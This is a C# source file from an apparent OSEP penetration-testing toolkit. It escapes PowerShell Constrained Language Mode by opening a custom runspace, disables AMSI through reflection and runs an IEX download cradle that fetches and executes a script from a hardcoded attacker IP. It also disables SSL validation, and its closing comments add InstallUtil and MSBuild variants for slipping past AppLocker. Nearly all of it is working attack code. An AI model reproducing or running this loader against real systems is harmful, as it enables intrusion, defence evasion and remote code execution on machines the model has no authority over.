/*
╔══════════════════════════════════════════════════════════════════════════════╗
║       CONSTRAINED LANGUAGE MODE (CLM) BYPASS — OSEP MANDATORY               ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  THE PROBLEM:                                                                ║
║  When AppLocker is configured, PowerShell enters "Constrained Language Mode" ║
║  which BLOCKS:                                                               ║
║    - .NET type access ([System.Runtime.InteropServices.Marshal])             ║
║    - Add-Type (can't compile C#)                                             ║
║    - New-Object for most COM objects                                          ║
║    - Reflection (our entire shellcode runner technique!)                      ║
║                                                                              ║
║  In CLM, our ps_runner_reflection.ps1 WILL FAIL because it uses             ║
║  reflection, Marshal.Copy, GetDelegateForFunctionPointer, etc.              ║
║                                                                              ║
║  THE BYPASS:                                                                 ║
║  CLM is enforced by the PowerShell HOST (powershell.exe). But if we create  ║
║  our OWN PowerShell runspace from C# code, it defaults to FullLanguage      ║
║  mode — AppLocker policy doesn't apply to custom runspaces!                  ║
║                                                                              ║
║  This C# program creates a runspace and runs our PowerShell payload          ║
║  inside it with FULL language features.                                      ║
║                                                                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  COMPILATION:                                                                ║
║                                                                              ║
║    Option 1 — csc.exe (on target Windows):                                   ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^                 ║
║      /target:exe /platform:x64 ^                                            ║
║      /reference:C:\Windows\assembly\GAC_MSIL\System.Management.Automation\  ║
║        1.0.0.0__31bf3856ad364e35\System.Management.Automation.dll ^          ║
║      /out:clm_bypass.exe ^                                                   ║
║      ps_runner_clm_bypass.cs                                                 ║
║                                                                              ║
║    Option 2 — Visual Studio:                                                 ║
║    Add reference to System.Management.Automation                             ║
║    Build → Release → x64                                                     ║
║                                                                              ║
║  USAGE:                                                                      ║
║    clm_bypass.exe                        (runs embedded download cradle)     ║
║    clm_bypass.exe -f script.ps1          (runs a local PS1 file)            ║
║    clm_bypass.exe -u http://IP/runner.ps1 (downloads and runs PS1)          ║
║    clm_bypass.exe -c "Get-Process"        (runs inline command)             ║
║                                                                              ║
║  DELIVERY VIA APPLOCKER BYPASS (Session 5):                                  ║
║    This exe itself may be blocked by AppLocker. Solutions:                    ║
║    - Compile as DLL and load via InstallUtil.exe                             ║
║    - Embed in MSBuild .csproj file                                           ║
║    - Place in a whitelisted directory (e.g., C:\Windows\Tasks)              ║
║    - Use the InstallUtil version at the bottom of this file                  ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
*/

using System;
using System.IO;
using System.Net;
using System.Text;
using System.Management.Automation;           // PowerShell SDK
using System.Management.Automation.Runspaces; // Runspace API

namespace CLMBypass
{
    class Program
    {
        // ============================================================
        // CONFIG — Your Kali IP and default cradle URL
        // ============================================================
        static string LHOST = "192.168.45.175";
        static string LPORT = "80";
        
        // Default: downloads and runs our AES cradle
        static string DEFAULT_URL = "http://192.168.45.175:80/ps_runner_cradle.ps1";

        // ============================================================
        // AMSI BYPASS (PowerShell-level, runs inside the runspace)
        // ============================================================
        // We inject this BEFORE running any payload.
        // It disables AMSI within our custom runspace.
        static string AMSI_BYPASS = @"
$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}}
$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'}
$f.SetValue($null,[IntPtr]::Zero)
";

        // ============================================================
        // CORE: Create a FullLanguage Runspace and Execute PowerShell
        // ============================================================
        static string RunInFullLanguage(string psScript)
        {
            /*
             HOW THIS BYPASSES CLM:
             
             1. When PowerShell.exe starts and AppLocker is configured,
                it checks the AppLocker policy and enters CLM.
             
             2. But our C# program is NOT powershell.exe. We're creating
                a NEW runspace using the PowerShell SDK (System.Management.Automation).
             
             3. The SDK creates runspaces in FullLanguage mode by default.
                AppLocker doesn't apply its CLM policy to custom runspaces
                because the check only happens in the PowerShell host.
             
             4. Inside our runspace, we can use ALL PowerShell features:
                reflection, Add-Type, .NET types, Marshal, everything.
            */
            
            // Create a new runspace — this is our "private PowerShell"
            Runspace runspace = RunspaceFactory.CreateRunspace();
            runspace.Open();
            
            // Verify we're in FullLanguage mode (for debugging)
            // You can remove this in production
            PowerShell verifyPS = PowerShell.Create();
            verifyPS.Runspace = runspace;
            verifyPS.AddScript("$ExecutionContext.SessionState.LanguageMode");
            var langMode = verifyPS.Invoke();
            Console.WriteLine("[*] Language Mode: " + langMode[0]);
            verifyPS.Dispose();
            
            // First: Run AMSI bypass inside the runspace
            PowerShell amsiPS = PowerShell.Create();
            amsiPS.Runspace = runspace;
            amsiPS.AddScript(AMSI_BYPASS);
            amsiPS.Invoke();
            
            if (amsiPS.HadErrors)
            {
                Console.WriteLine("[!] AMSI bypass had errors (may still work)");
            }
            else
            {
                Console.WriteLine("[+] AMSI bypass successful");
            }
            amsiPS.Dispose();

            // Now: Run the actual payload
            PowerShell payloadPS = PowerShell.Create();
            payloadPS.Runspace = runspace;
            payloadPS.AddScript(psScript);
            
            var results = payloadPS.Invoke();
            
            // Collect output
            StringBuilder output = new StringBuilder();
            foreach (var result in results)
            {
                output.AppendLine(result.ToString());
            }
            
            // Check for errors
            if (payloadPS.HadErrors)
            {
                foreach (var error in payloadPS.Streams.Error)
                {
                    output.AppendLine("[ERROR] " + error.ToString());
                }
            }
            
            payloadPS.Dispose();
            runspace.Close();
            
            return output.ToString();
        }

        // ============================================================
        // DOWNLOAD CRADLE — Fetch a PS1 from HTTP and run it
        // ============================================================
        static string DownloadAndRun(string url)
        {
            Console.WriteLine("[*] Downloading: " + url);
            
            WebClient wc = new WebClient();
            
            // Bypass SSL certificate validation (for HTTPS)
            ServicePointManager.ServerCertificateValidationCallback = 
                (sender, cert, chain, errors) => true;
            
            string script = wc.DownloadString(url);
            Console.WriteLine("[+] Downloaded " + script.Length + " bytes");
            
            return RunInFullLanguage(script);
        }

        // ============================================================
        // EMBEDDED RUNNER — Inline download cradle (default behavior)
        // ============================================================
        static string RunDefaultCradle()
        {
            // This PowerShell script downloads and runs our AES cradle
            // It runs INSIDE our FullLanguage runspace, so CLM doesn't matter
            string cradle = String.Format(@"
# Download cradle — runs in FullLanguage mode thanks to our C# runspace
$url = 'http://{0}:{1}/ps_runner_cradle.ps1'
IEX(New-Object Net.WebClient).DownloadString($url)
", LHOST, LPORT);
            
            return RunInFullLanguage(cradle);
        }

        // ============================================================
        // MAIN — Parse arguments and execute
        // ============================================================
        static void Main(string[] args)
        {
            Console.WriteLine(@"
╔═══════════════════════════════════════════╗
║   CLM BYPASS — FullLanguage Runspace      ║
║   OSEP Toolkit — Adaptix C2              ║
╚═══════════════════════════════════════════╝
");

            string output = "";

            if (args.Length == 0)
            {
                // No arguments: run default download cradle
                Console.WriteLine("[*] No args — running default cradle: " + DEFAULT_URL);
                output = RunDefaultCradle();
            }
            else if (args[0] == "-u" && args.Length >= 2)
            {
                // -u URL : download and run a remote PS1 file
                output = DownloadAndRun(args[1]);
            }
            else if (args[0] == "-f" && args.Length >= 2)
            {
                // -f file.ps1 : run a local PS1 file
                Console.WriteLine("[*] Running local file: " + args[1]);
                string script = File.ReadAllText(args[1]);
                output = RunInFullLanguage(script);
            }
            else if (args[0] == "-c" && args.Length >= 2)
            {
                // -c "command" : run an inline PowerShell command
                Console.WriteLine("[*] Running inline command");
                output = RunInFullLanguage(args[1]);
            }
            else
            {
                Console.WriteLine("Usage:");
                Console.WriteLine("  clm_bypass.exe                        Run default cradle");
                Console.WriteLine("  clm_bypass.exe -u http://IP/file.ps1  Download and run");
                Console.WriteLine("  clm_bypass.exe -f script.ps1          Run local file");
                Console.WriteLine("  clm_bypass.exe -c \"Get-Process\"       Run inline command");
                return;
            }

            if (!string.IsNullOrEmpty(output))
            {
                Console.WriteLine("\n[OUTPUT]\n" + output);
            }
        }
    }
}

/*
╔══════════════════════════════════════════════════════════════════════════════╗
║            INSTALLUTIL VERSION — For AppLocker Bypass (Session 5)            ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  If AppLocker blocks .exe execution, use InstallUtil bypass:                 ║
║  1. Save the code below as clm_bypass_installutil.cs                        ║
║  2. Compile as DLL:                                                          ║
║     csc.exe /target:library /platform:x64 ^                                 ║
║       /reference:System.Management.Automation.dll ^                          ║
║       /out:clm_bypass.dll clm_bypass_installutil.cs                         ║
║  3. Execute via InstallUtil (which IS whitelisted by AppLocker):             ║
║     C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe ^        ║
║       /logfile= /LogToConsole=false /U clm_bypass.dll                       ║
║                                                                              ║
║  NOTE: The /U flag triggers the Uninstall() method — that's where our       ║
║  payload runs. InstallUtil is a Microsoft-signed binary that AppLocker       ║
║  allows by default.                                                          ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝

--- SAVE THIS AS A SEPARATE FILE: clm_bypass_installutil.cs ---

using System;
using System.IO;
using System.Net;
using System.Text;
using System.Configuration.Install;
using System.Management.Automation;
using System.Management.Automation.Runspaces;

[System.ComponentModel.RunInstaller(true)]
public class Bypass : Installer
{
    // InstallUtil calls Uninstall() when /U is passed
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        // AMSI bypass
        string amsi = @"
$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}}
$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'}
$f.SetValue($null,[IntPtr]::Zero)
";
        // Download cradle — change IP to yours
        string cradle = @"
IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')
";
        Runspace rs = RunspaceFactory.CreateRunspace();
        rs.Open();
        
        // Bypass AMSI first
        PowerShell a = PowerShell.Create();
        a.Runspace = rs;
        a.AddScript(amsi);
        a.Invoke();
        a.Dispose();
        
        // Run payload
        PowerShell ps = PowerShell.Create();
        ps.Runspace = rs;
        ps.AddScript(cradle);
        ps.Invoke();
        ps.Dispose();
        rs.Close();
    }
}

═══════════════════════════════════════════════════════════════════════════════

--- MSBUILD VERSION: clm_bypass_msbuild.csproj ---

If both .exe and DLL are blocked, use MSBuild:

<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Build">
    <CLMBypassTask />
  </Target>
  <UsingTask TaskName="CLMBypassTask" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Reference Include="System.Management.Automation" />
      <Code Type="Class" Language="cs">
<![CDATA[
using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using Microsoft.Build.Framework;
using Microsoft.Build.Utilities;

public class CLMBypassTask : Task
{
    public override bool Execute()
    {
        Runspace rs = RunspaceFactory.CreateRunspace();
        rs.Open();
        
        // AMSI bypass
        PowerShell a = PowerShell.Create();
        a.Runspace = rs;
        a.AddScript("$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}};$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'};$f.SetValue($null,[IntPtr]::Zero)");
        a.Invoke();
        a.Dispose();
        
        // Download cradle
        PowerShell ps = PowerShell.Create();
        ps.Runspace = rs;
        ps.AddScript("IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')");
        ps.Invoke();
        ps.Dispose();
        rs.Close();
        return true;
    }
}
]]>
      </Code>
    </Task>
  </UsingTask>
</Project>

Execute with:
  C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe clm_bypass.csproj

*/
